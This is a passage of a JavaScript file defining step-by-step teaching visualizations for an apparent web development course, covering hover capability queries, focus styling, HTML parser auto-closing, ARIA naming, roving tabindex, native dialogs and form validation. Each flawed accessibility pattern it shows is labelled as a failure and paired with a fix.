                    stage: rowHTML("4. Sub-Pixel 767.6px", [{ t: "767.6px < 768px -> cleanly renders mobile base with 0 dead zone", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Mobile-first base styles plus <code>@media (width &gt;= 48rem)</code> protect both fractional-DPR displays and large-font users.",
                },
            ]);
        },
    };

    VIZ["q14-responsive-hover-gate"] = {
        title: "Capability Queries: Hover-Only Trap vs (hover: hover) and (pointer: fine)",
        legend: [["lg-out", "unreachable action"], ["lg-done", "accessible on touch, keyboard & mouse"], ["lg-act", "checking capability"]],
        options: [
            { value: "safe", label: "Optimal: Visible Default + (hover: hover) + :focus-within" },
            { value: "trap", label: "Baseline: Unconditional .edit-btn { opacity: 0 }" },
        ],
        build(opt = "safe") {
            if (opt === "trap") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Rule", [{ t: ".edit-btn { opacity: 0 } .bar:hover .edit-btn { opacity: 1 }", c: "is-act" }]),
                        note: "Initial scene: Designer hides <code>[Edit]</code> until hover to make desktop screenshots look minimal.",
                    },
                    {
                        stage: rowHTML("iPad Pro (1024px wide!)", [{ t: "Wide screen, COARSE touch pointer -> 0 hover cursor -> [Edit] INVISIBLE!", c: "is-out" }]),
                        note: "Step 1: Even at <code>1024px</code> viewport width, touch tablets have no continuous hover — users never discover <code>[Edit]</code> exists!",
                    },
                    {
                        stage: rowHTML("Desktop Keyboard Tab", [{ t: "Tab focuses [Edit] while :hover is false -> button stays opacity: 0!", c: "is-out" }]),
                        note: "Step 2: Sighted desktop keyboard users tab onto an invisible control with zero visual feedback.",
                    },
                    {
                        stage: rowHTML("verdict", [{ t: "Never equate wide screen width with a mouse pointer", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Unconditional hover-hiding fails both touchscreen tablets/phones and keyboard navigation.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("1. Touch-Safe Default", [{ t: ".edit-btn { opacity: 1 } -> Visible on all phones & touch tablets!", c: "is-done" }]),
                    note: "Step 1: Default <code>opacity: 1</code> guarantees every touchscreen user sees the action immediately.",
                },
                {
                    stage: rowHTML("2. Capability Check", [{ t: "@media (hover: hover) and (pointer: fine) { .edit-btn { opacity: 0 } }", c: "is-act" }]),
                    note: "Step 2: Opt into hover-decluttering strictly when the primary input supports true continuous fine-pointer hover.",
                },
                {
                    stage: rowHTML("3. Mouse & Keyboard Reveal", [{ t: ".bar:hover .edit-btn, .bar:focus-within .edit-btn { opacity: 1 }", c: "is-done" }]),
                    note: "Step 3: Pairing <code>:hover</code> with <code>:focus-within</code> reveals the button the instant keyboard <code>Tab</code> enters the row!",
                },
                {
                    stage: rowHTML("All Devices Pass", [{ t: "iPhone/iPad: always visible", c: "is-done" }, { t: "Mouse: hover fade", c: "is-done" }, { t: "Tab: focus reveal", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Gate hover-only progressive polish behind <code>(hover: hover) and (pointer: fine)</code> and always pair <code>:hover</code> with <code>:focus-within</code>.",
                },
            ]);
        },
    };

    VIZ["t15-custom-props-states"] = {
        title: "Live DOM Scoping of --custom-properties & Explicit Compositor Transitions",
        legend: [["lg-done", "inherited / scoped token"], ["lg-act", "local subtree override"]],
        build() {
            const W = 800, H = 220;
            const nodes = {
                root: { x: 290, y: 12, w: 220, h: 40, label: ":root", sub: "--accent: #0284c7 (sky)" },
                btn1: { x: 80, y: 124, w: 230, h: 44, label: "button.btn", sub: "var(--accent) -> #0284c7" },
                danger: { x: 470, y: 84, w: 260, h: 40, label: "section[data-tone='danger']", sub: "--accent: #f43f5e (rose)" },
                btn2: { x: 485, y: 162, w: 230, h: 42, label: "button.btn", sub: "var(--accent) -> #f43f5e" },
            };
            const edges = [{ a: "root", b: "btn1" }, { a: "root", b: "danger" }, { a: "danger", b: "btn2" }];
            return buildTraceFrames([
                {
                    stage: scene(W, H, nodes, edges, { n: { root: "n-act" } }),
                    note: "Step 1: <code>:root</code> declares global semantic token <code>--accent: #0284c7</code>.",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { root: "n-done", btn1: "n-done" }, e: { "root>btn1": "e-done" } }),
                    note: "Step 2: Standard <code>button.btn</code> inherits <code>--accent</code> down the DOM tree and renders sky blue.",
                },
                {
                    stage: scene(W, H, nodes, edges, { n: { root: "n-done", btn1: "n-done", danger: "n-act", btn2: "n-act" }, e: { "root>danger": "e-act", "danger>btn2": "e-act" } }),
                    note: "Step 3: <code>[data-tone=\"danger\"] { --accent: #f43f5e; }</code> shadows <code>--accent</code> locally — the exact same <code>.btn</code> class renders rose inside it!",
                },
                {
                    stage: rowHTML("States & Motion", [
                        { t: ":focus-visible (keyboard ring only)", c: "is-done" },
                        { t: "transition: transform 120ms, filter 120ms", c: "is-done" },
                    ]),
                    note: "<b>Conclusion.</b> DOM-scoped custom properties re-theme entire subtrees without extra component selectors, while explicit transition lists animate only what you planned.",
                },
            ]);
        },
    };

    VIZ["q15-focus-within-tokens"] = {
        title: "Composite Search Pill: outline: none + transition: all vs :focus-within",
        legend: [["lg-out", "keyboard blind / unplanned motion"], ["lg-done", "composite ring + fast transition"], ["lg-act", "user action"]],
        options: [
            { value: "clean", label: "Optimal: :focus-within Pill + :focus-visible CTA" },
            { value: "bad", label: "Baseline: outline: none + transition: all 300ms" },
        ],
        build(opt = "clean") {
            if (opt === "bad") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("1. Tab to <input>", [{ t: "input:focus { outline: none } -> 0px visual focus indicator!", c: "is-out" }]),
                        note: "Step 1: Removing input outline without styling the outer pill leaves keyboard users guessing whether the search bar is active.",
                    },
                    {
                        stage: rowHTML("2. Tab to [Run] Button", [{ t: "button:focus { outline: none } -> WCAG 2.4.7 Level AA FAILURE!", c: "is-out" }]),
                        note: "Step 2: Pressing <code>Tab</code> onto <code>[Run]</code> shows zero ring — user has no idea pressing <code>Enter</code> will submit!",
                    },
                    {
                        stage: rowHTML("3. Cross a Breakpoint", [{ t: "padding: 6px -> 12px is now animated: layout on every frame for 300ms", c: "is-out" }]),
                        note: "Step 3: <code>transition: all</code> animates every computed value that changes, so a media query that changes <code>padding</code> or <code>font-size</code> now runs layout for 300ms.",
                    },
                    {
                        stage: rowHTML("verdict", [{ t: "Broken keyboard usability + unplanned layout animations", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Never use bare <code>outline: none</code> or <code>transition: all</code> in production UI.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("1. Focus Inner <input>", [{ t: ".search-pill:focus-within -> outer pill border turns --pill-accent + 3px glow!", c: "is-done" }]),
                    note: "Step 1: Suppressing the inner input's raw box outline is safe ONLY because <code>.search-pill:focus-within</code> lights the entire outer pill!",
                },
                {
                    stage: rowHTML("2. Tab to [Run] Button", [{ t: "button:focus-visible -> crisp 2px #f8fafc ring + pill stays lit!", c: "is-done" }]),
                    note: "Step 2: Keyboard <code>Tab</code> onto <code>[Run]</code> displays a high-contrast <code>:focus-visible</code> ring (staying quiet on mouse clicks).",
                },
                {
                    stage: rowHTML("3. Explicit Transitions", [{ t: "transition: border-color 150ms, box-shadow 150ms (nothing else animates)", c: "is-done" }]),
                    note: "Step 3: Only the two listed paint properties animate; size changes at a breakpoint apply at once.",
                },
                {
                    stage: rowHTML("4. Subtree Token Theme", [{ t: "[data-tone='danger'] { --pill-accent: #f43f5e } -> updates border, glow & button!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> One <code>--pill-accent</code> token plus <code>:focus-within</code> and <code>:focus-visible</code> powers accessible, re-themeable composite controls.",
                },
            ]);
        },
    };
});

/* ==========================================================================
   UNITS 4 & 5 — ADVANCED: HTML5 PARSER, A11Y, TOP LAYER, @LAYER, :HAS(),
   STACKING CONTEXTS, SUBGRID, @CONTAINER & ANCHOR POSITIONING (Topics 17–29)
   ========================================================================== */

window.COURSE_VIZ_PLUGINS.push((api) => {
    const {
        VIZ,
        cellsHTML,
        dataGridHTML,
        svgHTML,
        boxHTML,
        capHTML,
        bandHTML,
        arrowHTML,
        panesHTML,
        scene,
        rowHTML,
        stackHTML,
    } = api;

    const layoutStageSVG = (W, H, outerLabel, boxes) => {
        let s = bandHTML(12, 10, W - 24, H - 20, outerLabel);
        boxes.forEach((b) => {
            s += boxHTML(b.x, b.y, b.w, b.h, b.label, b.state || "n-idle", b.sub || "");
        });
        return svgHTML(W, H, s);
    };

    const trace = (steps) => steps.map((st) => ({ stage: st.stage, note: st.note }));

    VIZ["t17-html5-parser"] = {
        title: "HTML5 Tree Builder Error Recovery: <p>Intro <div>Box</div></p>",
        legend: [["lg-act", "current token"], ["lg-out", "implicit close / phantom node"], ["lg-done", "constructed DOM sibling"]],
        build() {
            const tokens = ["<p>", "Intro ", "<div>", "Box", "</div>", "</p>"];
            return trace([
                {
                    stage: stackHTML(
                        cellsHTML(tokens, { 0: "is-active", 1: "is-active" }, { 0: "open <p>" }),
                        rowHTML("Open Stack", [{ t: "html -> body -> p", c: "is-act" }])
                    ),
                    note: "Tokens 1–2: Parser pushes <code>&lt;p&gt;</code> onto the stack of open elements and appends phrasing text <code>\"Intro \"</code>.",
                },
                {
                    stage: stackHTML(
                        cellsHTML(tokens, { 0: "is-done", 1: "is-done", 2: "is-out" }, { 2: "FORBIDDEN in <p>!" }),
                        rowHTML("Auto-Close!", [{ t: "<div> is Flow content -> implicitly closes </p> FIRST!", c: "is-out" }])
                    ),
                    note: "Token 3 (<code>&lt;div&gt;</code>): Because <code>&lt;p&gt;</code> only permits Phrasing content, the tree builder implicitly closes <code>&lt;/p&gt;</code> immediately!",
                },
                {
                    stage: stackHTML(
                        cellsHTML(tokens, { 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-active", 4: "is-active" }, { 3: "sibling div" }),
                        panesHTML([
                            { title: "Constructed Siblings under <body>", items: [{ text: "1. <p>Intro </p>", cls: "is-done" }, { text: "2. <div>Box</div> (SIBLING, not child!)", cls: "is-act" }] },
                        ])
                    ),
                    note: "Tokens 4–5: <code>&lt;div&gt;Box&lt;/div&gt;</code> inserts as a <b>sibling</b> after <code>&lt;p&gt;</code> — breaking any <code>p .box</code> CSS selector!",
                },
                {
                    stage: stackHTML(
                        cellsHTML(tokens, { 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done", 4: "is-done", 5: "is-out" }, { 5: "stray </p>!" }),
                        panesHTML([
                            { title: "Final Browser DOM (3 Siblings!)", items: [{ text: "1. <p>Intro </p>", cls: "is-done" }, { text: "2. <div>Box</div>", cls: "is-done" }, { text: "3. <p></p> (phantom empty paragraph!)", cls: "is-out" }] },
                        ])
                    ),
                    note: "<b>Conclusion.</b> Stray trailing <code>&lt;/p&gt;</code> synthesizes an empty <code>&lt;p&gt;&lt;/p&gt;</code>, splitting 1 JSX/SSR node into 3 DOM siblings and crashing hydration.",
                },
            ]);
        },
    };

    VIZ["q17-parser-autoclose"] = {
        title: "Tooltip Inside Paragraph: Flow <div> Split vs Phrasing <span>",
        legend: [["lg-out", "DOM split / hydration crash"], ["lg-done", "intact <p> subtree"]],
        options: [
            { value: "phrasing", label: "Optimal: Phrasing <span role='tooltip'> + CSS display:block" },
            { value: "split", label: "Baseline: <div class='tooltip-box'> Inside <p>" },
        ],
        build(opt = "phrasing") {
            if (opt === "split") {
                return trace([
                    {
                        stage: rowHTML("Author HTML", [{ t: "<p class='lead'>Hover <span>SLA<div>99.99%</div></span> for details.</p>", c: "is-act" }]),
                        note: "Step 1: Component renders <code>&lt;div class=\"tooltip-box\"&gt;</code> inside an inline trigger inside <code>&lt;p class=\"lead\"&gt;</code>.",
                    },
                    {
                        stage: rowHTML("Parser Ejection", [{ t: "<div> forces <span> AND <p class='lead'> to auto-close prematurely!", c: "is-out" }]),
                        note: "Step 2: HTML5 parser ejects <code>&lt;div&gt;</code> outside <code>p.lead</code>.",
                    },
                    {
                        stage: panesHTML([
                            { title: "Actual DOM Under <main>", items: [{ text: "<p class='lead'>Hover <span>SLA</span></p>", cls: "is-cmp" }, { text: "<div class='tooltip-box'>99.99%</div>", cls: "is-out" }, { text: "' for details.' + <p></p>", cls: "is-out" }] },
                        ]),
                        note: "Step 3: <code>.lead .tooltip-box</code> matches <code>0</code> nodes, trailing text sits naked outside <code>&lt;p&gt;</code>, and React/Vue hydration throws a mismatch error!",
                    },
                    {
                        stage: rowHTML("rule", [{ t: "HTML content models check TAG NAMES, never CSS display modes!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never nest Flow elements (<code>&lt;div&gt;</code>, <code>&lt;ul&gt;</code>, <code>&lt;h3&gt;</code>) inside Phrasing-only <code>&lt;p&gt;</code> tags.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("Step 1: Phrasing Tag", [{ t: "<p class='lead'>Hover <span class='trigger'><span role='tooltip'>99.99%</span></span></p>", c: "is-act" }]),
                    note: "Step 1: Replace inner <code>&lt;div&gt;</code> with phrasing <code>&lt;span id=\"sla-tip\" role=\"tooltip\"&gt;</code>.",
                },
                {
                    stage: rowHTML("Step 2: Parser Check", [{ t: "<span> inside <span> inside <p> -> 100% valid Phrasing content model!", c: "is-done" }]),
                    note: "Step 2: HTML5 tree builder keeps the entire paragraph intact as one single <code>p.lead</code> node.",
                },
                {
                    stage: rowHTML("Step 3: CSS Block Box", [{ t: ".lead .tooltip-box { position: absolute; display: block }", c: "is-done" }]),
                    note: "Step 3: CSS freely turns <code>span.tooltip-box</code> into an absolutely positioned block box after parsing!",
                },
                {
                    stage: rowHTML("Verified", [{ t: "0 hydration errors", c: "is-done" }, { t: ".lead .tooltip-box matches", c: "is-done" }, { t: "aria-describedby wired", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Keep phrasing tags inside <code>&lt;p&gt;</code> (or switch outer wrapper to <code>&lt;div class=\"lead\"&gt;</code>) and let CSS control box display.",
                },
            ]);
        },
    };

    VIZ["t18-a11y-tree"] = {
        title: "W3C Accessible Name Computation Priority Ladder",
        legend: [["lg-done", "winning name source"], ["lg-cmp", "overridden lower priority"], ["lg-act", "evaluating step"]],
        build() {
            const ladder = ["1. aria-labelledby", "2. aria-label", "3. <label for> / alt", "4. Inner text (+ ::before)", "5. title fallback"];
            return trace([
                {
                    stage: cellsHTML(ladder, { 0: "is-active" }, { 0: "HIGHEST" }),
                    note: "Priority 1 (<code>aria-labelledby=\"hdr action\"</code>): Concatenates referenced IDs' text — overrides <code>aria-label</code> and inner text (even if referenced nodes are <code>hidden</code>!).",
                },
                {
                    stage: cellsHTML(ladder, { 0: "is-dim", 1: "is-active" }, { 1: "overrides text" }),
                    note: "Priority 2 (<code>aria-label=\"Close modal\"</code>): Invisible string override — useful for icon-only buttons like <code>&times;</code>.",
                },
                {
                    stage: cellsHTML(ladder, { 0: "is-dim", 1: "is-dim", 2: "is-done" }, { 2: "HTML native" }),
                    note: "Priority 3 (<code>&lt;label for&gt;</code> / <code>alt</code> / <code>&lt;legend&gt;</code> / <code>&lt;caption&gt;</code>): Visible native HTML association — preferred by First Rule of ARIA!",
                },
                {
                    stage: cellsHTML(ladder, { 0: "is-dim", 1: "is-dim", 2: "is-dim", 3: "is-active", 4: "is-cmp" }, { 3: "incl. CSS content!" }),
                    note: "Priority 4–5: Element inner text (including CSS <code>::before</code>/<code>::after</code> <code>content</code> glyphs!), with <code>title</code> as fragile last resort.",
                },
                {
                    stage: rowHTML("WCAG 2.5.3 Rule", [{ t: "Start aria-label with visible button text ('Buy' -> 'Buy Enterprise') so Voice Control works!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Prefer visible native labels/text first, use <code>aria-labelledby</code> to join existing context, and preserve visible words inside <code>aria-label</code>.",
                },
            ]);
        },
    };

    VIZ["q18-a11y-audit-fixes"] = {
        title: "Fixing 3 Fatal A11y Bugs: Unnamed SVG, Focusable aria-hidden & Late Toast",
        legend: [["lg-out", "WCAG failure"], ["lg-done", "verified accessible"]],
        options: [
            { value: "fixed", label: "Optimal: aria-label + inert + Persistent role='status'" },
            { value: "broken", label: "Baseline: Unnamed Icon + aria-hidden Trap + Late Live Div" },
        ],
        build(opt = "fixed") {
            if (opt === "broken") {
                return trace([
                    {
                        stage: rowHTML("Bug 1: <button><svg>...</svg></button>", [{ t: "Accessible Name = '' -> Screen reader just says 'button'!", c: "is-out" }]),
                        note: "Failure 1 (ARIA Rule 5): Icon-only button has zero text or label, leaving blind users guessing what pressing it does.",
                    },
                    {
                        stage: rowHTML("Bug 2: <aside aria-hidden='true' style='opacity:0'>", [{ t: "Inner <a href> stays in Tab order while silenced in VoiceOver!", c: "is-out" }]),
                        note: "Failure 2 (ARIA Rule 4): Never put <code>aria-hidden=\"true\"</code> on a container holding focusable controls — keyboard <code>Tab</code> falls into a silent black hole!",
                    },
                    {
                        stage: rowHTML("Bug 3: Late-Mounted <div aria-live='polite'>Saved</div>", [{ t: "Container & text inserted together -> NVDA/JAWS misses announcement!", c: "is-out" }]),
                        note: "Failure 3: Screen readers only watch <b>mutations inside already-registered</b> live regions.",
                    },
                    {
                        stage: rowHTML("audit", [{ t: "3 critical assistive-technology blockers in one notification drawer", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Hiding pixels with <code>opacity: 0</code> + <code>aria-hidden</code> without disabling focus breaks keyboard navigation.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("Fix 1: Named Icon Button", [{ t: "<button aria-label='Close notifications'><svg aria-hidden='true'>", c: "is-done" }]),
                    note: "Step 1: Name the <code>&lt;button&gt;</code> explicitly and mark the purely decorative <code>&lt;svg aria-hidden=\"true\"&gt;</code>.",
                },
                {
                    stage: rowHTML("Fix 2: Native inert Attribute", [{ t: "<aside class='drawer-closed' inert> -> removes Tab, Clicks & A11y together!", c: "is-done" }]),
                    note: "Step 2: HTML <code>inert</code> atomically disables keyboard focus, pointer hit-testing, and Accessibility Tree exposure while closed!",
                },
                {
                    stage: rowHTML("Fix 3: Pre-Mounted Live Region", [{ t: "<div id='toast-region' role='status' aria-live='polite'></div> on load", c: "is-done" }]),
                    note: "Step 3: Keep an empty <code>role=\"status\"</code> container mounted from page load and update its <code>textContent</code> when events complete.",
                },
                {
                    stage: rowHTML("Verified", [{ t: "Clear button name", c: "is-done" }, { t: "0 ghost Tab stops", c: "is-done" }, { t: "100% toast speech", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Explicit icon labels, <code>inert</code> off-canvas state, and persistent <code>role=\"status\"</code> containers satisfy WCAG AA cleanly.",
                },
            ]);
        },
    };

    VIZ["t19-roving-tabindex"] = {
        title: "Roving tabindex Across a 4-Item Composite Toolbar / Tablist",
        legend: [["lg-done", "tabindex='0' (active Tab stop)"], ["lg-cmp", "tabindex='-1' (Arrow-focusable)"], ["lg-act", "keypress"]],
        build() {
            const tabs = ["Overview", "Metrics", "Logs", "Alerts"];
            return trace([
                {
                    stage: stackHTML(
                        cellsHTML(tabs, { 0: "is-done", 1: "is-dim", 2: "is-dim", 3: "is-dim" }, { 0: "tabindex=0", 1: "-1", 2: "-1", 3: "-1" }),
                        rowHTML("Key: Tab", [{ t: "Enters tablist at 'Overview' (1 single Tab stop for whole group!)", c: "is-act" }])
                    ),
                    note: "Initial state: Only <code>Overview</code> has <code>tabindex=\"0\"</code>; siblings carry <code>tabindex=\"-1\"</code> so pressing <code>Tab</code> again jumps straight into the panel!",
                },
                {
                    stage: stackHTML(
                        cellsHTML(tabs, { 0: "is-dim", 1: "is-done", 2: "is-dim", 3: "is-dim" }, { 0: "-1", 1: "tabindex=0", 2: "-1", 3: "-1" }),
                        rowHTML("Key: ArrowRight", [{ t: "Moves tabindex='0' + .focus() to 'Metrics' (idx 0 -> 1)", c: "is-act" }])
                    ),
                    note: "Pressing <code>ArrowRight</code> shifts <code>tabindex=\"0\"</code> to <code>Metrics</code>, sets <code>Overview</code> to <code>-1</code>, and calls <code>metricsTab.focus()</code>.",
                },
                {
                    stage: stackHTML(
                        cellsHTML(tabs, { 0: "is-dim", 1: "is-dim", 2: "is-dim", 3: "is-done" }, { 0: "-1", 1: "-1", 2: "-1", 3: "tabindex=0" }),
                        rowHTML("Key: End", [{ t: "Jumps directly to last item 'Alerts' (idx 3)", c: "is-act" }])
                    ),
                    note: "Pressing <code>End</code> jumps straight to index <code>3</code> (<code>Alerts</code>); pressing <code>ArrowRight</code> once more wraps modulo <code>4</code> back to <code>0</code>!",
                },
                {
                    stage: stackHTML(
                        cellsHTML(tabs, { 0: "is-done", 1: "is-dim", 2: "is-dim", 3: "is-dim" }, { 0: "wrapped -> 0", 1: "-1", 2: "-1", 3: "-1" }),
                        rowHTML("Key: Tab (Exit)", [{ t: "Leaves tablist in 1 keystroke; Shift+Tab returns to last active tab!", c: "is-done" }])
                    ),
                    note: "<b>Conclusion.</b> Roving <code>tabindex</code> turns N-button toolbars and tablists into <code>1</code> fast <code>Tab</code> stop with smooth wrap-around arrow navigation.",
                },
            ]);
        },
    };

    VIZ["q19-tablist-roving"] = {
        title: "WAI-ARIA Tablist Navigation: 3 Plain Buttons vs Roving tabindex",
        legend: [["lg-out", "extra Tab stops / no role"], ["lg-done", "1 Tab stop + APG roles"]],
        options: [
            { value: "roving", label: "Optimal: role='tablist' + Roving tabindex + Arrow Keys" },
            { value: "naive", label: "Baseline: 3 Plain <button> Elements" },
        ],
        build(opt = "roving") {
            if (opt === "naive") {
                return trace([
                    {
                        stage: cellsHTML(["[Overview]", "[Metrics]", "[Logs]", "[Panel Content Link]"], { 0: "is-active" }, { 0: "Tab #1" }),
                        note: "Tab #1 lands on <code>Overview</code>, announced only as generic <em>\"Overview, button\"</em> (missing <em>\"tab, 1 of 3, selected\"</em>).",
                    },
                    {
                        stage: cellsHTML(["[Overview]", "[Metrics]", "[Logs]", "[Panel Content Link]"], { 1: "is-out", 2: "is-out" }, { 1: "Tab #2", 2: "Tab #3" }),
                        note: "User must press <code>Tab</code> through every inactive tab button just to reach the active panel's content! (In a 12-button toolbar = 12 presses!)",
                    },
                    {
                        stage: rowHTML("ArrowRight Pressed", [{ t: "Nothing happens — plain buttons ignore ArrowLeft / ArrowRight!", c: "is-out" }]),
                        note: "Expecting standard desktop/APG arrow-key switching fails completely.",
                    },
                    {
                        stage: rowHTML("verdict", [{ t: "Missing role='tablist', aria-selected, aria-controls, and roving tabindex", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Composite widgets require WAI-ARIA roles plus roving <code>tabindex</code> keyboard management.",
                    },
                ]);
            }
            return trace([
                {
                    stage: cellsHTML(["Overview (tab, sel=true, ti=0)", "Metrics (ti=-1)", "Logs (ti=-1)"], { 0: "is-done", 1: "is-dim", 2: "is-dim" }),
                    note: "Step 1: <code>role=\"tablist\"</code> wraps <code>role=\"tab\"</code> buttons; only active <code>Overview</code> carries <code>tabindex=\"0\"</code> and <code>aria-selected=\"true\"</code>.",
                },
                {
                    stage: rowHTML("Press Tab Once More", [{ t: "Skips inactive tabs -> lands directly on #panel-overview (role='tabpanel')!", c: "is-done" }]),
                    note: "Step 2: Pressing <code>Tab</code> bypasses inactive tabs straight into the active <code>tabpanel</code> in a single keystroke!",
                },
                {
                    stage: cellsHTML(["Overview (ti=-1)", "Metrics (tab, sel=true, ti=0)", "Logs (ti=-1)"], { 0: "is-dim", 1: "is-done", 2: "is-dim" }),
                    note: "Step 3: Inside the tablist, <code>ArrowRight</code> activates <code>Metrics</code>, updates <code>aria-selected</code>, swaps <code>hidden</code> panels, and roves <code>tabindex=\"0\"</code>.",
                },
                {
                    stage: rowHTML("Shift + Tab Memory", [{ t: "Returning from panel via Shift+Tab lands right back on 'Metrics'!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Roving <code>tabindex</code> remembers the active tab naturally because only that tab holds <code>tabindex=\"0\"</code>.",
                },
            ]);
        },
    };

    VIZ["t20-top-layer-primitives"] = {
        title: "Browser Top Layer Plane vs Document overflow: hidden & z-index: 999999",
        legend: [["lg-out", "trapped in document tree"], ["lg-done", "Top Layer (above everything!)"], ["lg-act", "promoting"]],
        build() {
            return trace([
                {
                    stage: layoutStageSVG(760, 150, "Document Stacking Tree (Sticky Header z-index: 999999 + Card overflow: hidden)", [
                        { x: 40, y: 28, w: 680, h: 34, label: "header (z-index: 999999)", state: "n-cmp" },
                        { x: 40, y: 74, w: 420, h: 56, label: "div.card (overflow: hidden; transform: scale(1))", state: "n-idle" },
                    ]),
                    note: "Initial scene: A nested trigger sits inside a card with both <code>overflow: hidden</code> and <code>transform: scale(1)</code>, beneath a <code>z-index: 999999</code> header.",
                },
                {
                    stage: rowHTML("1. dialog.showModal()", [{ t: "Promoted to Top Layer [0] + renders ::backdrop + marks document inert!", c: "is-act" }]),
                    note: "Step 1: Calling <code>dialog.showModal()</code> lifts <code>&lt;dialog&gt;</code> out of document stacking into the browser's dedicated <b>Top Layer</b> plane!",
                },
                {
                    stage: rowHTML("2. Open Help [popover]", [{ t: "Promoted to Top Layer [1] -> stacks cleanly ABOVE open dialog AND z-index:999999!", c: "is-act" }]),
                    note: "Step 2: Opening a <code>popover=\"auto\"</code> inside the dialog promotes it to Top Layer slot <code>[1]</code> (last promoted paints on top!).",
                },
                {
                    stage: layoutStageSVG(760, 156, "Top Layer Renders Above Entire Document Tree & Ignores Ancestor Clipping!", [
                        { x: 40, y: 28, w: 680, h: 32, label: "Document Tree (inert behind ::backdrop)", state: "n-idle" },
                        { x: 140, y: 68, w: 480, h: 42, label: "Top Layer [0]: <dialog open> + ::backdrop", state: "n-done" },
                        { x: 260, y: 114, w: 280, h: 30, label: "Top Layer [1]: [popover]:popover-open", state: "n-done" },
                    ]),
                    note: "<b>Conclusion.</b> Native <code>&lt;dialog&gt;</code> and <code>[popover]</code> render in the Top Layer, escaping <code>z-index</code> wars and <code>overflow: hidden</code> clipping with zero JS portals.",
                },
            ]);
        },
    };

    VIZ["q20-dialog-top-layer"] = {
        title: "Native <dialog> Modal Lifecycle & Avoiding the display: flex CSS Trap",
        legend: [["lg-out", "closed dialog stuck visible!"], ["lg-done", "clean Top-Layer modal"]],
        options: [
            { value: "scoped", label: "Optimal: dialog[open] { display: grid } + method='dialog'" },
            { value: "trap", label: "Baseline Bug: Unscoped .confirm-dialog { display: flex }" },
        ],
        build(opt = "scoped") {
            if (opt === "trap") {
                return trace([
                    {
                        stage: rowHTML("UA Default Rule", [{ t: "dialog:not([open]) { display: none } (User-Agent origin)", c: "is-cmp" }]),
                        note: "Step 1: Browser User-Agent stylesheet hides closed <code>&lt;dialog&gt;</code> elements via <code>display: none</code>.",
                    },
                    {
                        stage: rowHTML("Author CSS Bug", [{ t: ".confirm-dialog { display: flex } (Author origin BEATS User-Agent!)", c: "is-out" }]),
                        note: "Step 2: Writing unscoped <code>display: flex</code> in Author CSS overrides UA <code>display: none</code>!",
                    },
                    {
                        stage: rowHTML("Page Load Symptom", [{ t: "Closed <dialog> renders permanently visible inline on page load!", c: "is-out" }]),
                        note: "Step 3: Even after calling <code>dialog.close()</code>, removing <code>[open]</code> fails to hide the dialog box!",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "ALWAYS scope layout display to dialog[open] (and [popover]:popover-open)!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never set <code>display: flex | grid</code> on bare <code>dialog</code> or <code>[popover]</code> selectors without their open-state attribute/pseudo-class.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Closed State", [{ t: "No [open] attr -> UA display: none hides dialog cleanly", c: "is-done" }]),
                    note: "Step 1: Scoping <code>.confirm-dialog[open] { display: grid; }</code> leaves closed dialogs hidden at <code>0px</code>.",
                },
                {
                    stage: rowHTML("2. trigger -> showModal()", [{ t: "Promotes to Top Layer + ::backdrop + traps Tab + autofocuses [Cancel]", c: "is-act" }]),
                    note: "Step 2: <code>showModal()</code> makes the background page <code>inert</code> and focuses non-destructive <code>Cancel</code> safely.",
                },
                {
                    stage: rowHTML("3. Submit value='delete'", [{ t: "<form method='dialog'> sets dialog.returnValue = 'delete' & closes!", c: "is-done" }]),
                    note: "Step 3: Native <code>method=\"dialog\"</code> closes the modal and records the clicked button's <code>value</code> with zero JS click boilerplate.",
                },
                {
                    stage: rowHTML("4. Focus Restored", [{ t: "Browser automatically restores .focus() back to #delete-trigger!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>&lt;dialog&gt;</code> + <code>.confirm-dialog[open]</code> + <code>&lt;form method=\"dialog\"&gt;</code> handles Top Layer, focus trapping, Escape, and focus restoration natively.",
                },
            ]);
        },
    };

    VIZ["t21-validity-lifecycle"] = {
        title: "Native Form Constraint Validation & ValidityState Lifecycle",
        legend: [["lg-act", "checking constraint"], ["lg-out", "invalid flag true"], ["lg-done", "all flags clear -> valid"]],
        build() {
            return trace([
                {
                    stage: rowHTML("Initial Untouched Load", [{ t: "input[required] value='' -> :invalid=true, :user-invalid=FALSE (calm UI!)", c: "is-done" }]),
                    note: "Stage 1: On page load, <code>:user-invalid</code> stays false so untouched empty fields don't shout premature red errors.",
                },
                {
                    stage: panesHTML([
                        { title: "User Types 'abc' & Blurs", items: [{ text: "minlength='8' -> validity.tooShort = true", cls: "is-out" }, { text: "validity.valid = false", cls: "is-out" }] },
                        { title: "Visual & ARIA State", items: [{ text: ":user-invalid matches -> red border", cls: "is-act" }, { text: "aria-invalid='true' + #err-msg", cls: "is-act" }] },
                    ]),
                    note: "Stage 2: After dirty blur (or submit attempt), <code>tooShort</code> fails and <code>:user-invalid</code> activates inline error feedback.",
                },
                {
                    stage: rowHTML("Submit While Invalid", [{ t: "form.checkValidity() === false -> preventDefault() + firstInvalid.focus()", c: "is-out" }]),
                    note: "Stage 3: Custom submit handler blocks network POST and moves keyboard focus directly to the first invalid control.",
                },
                {
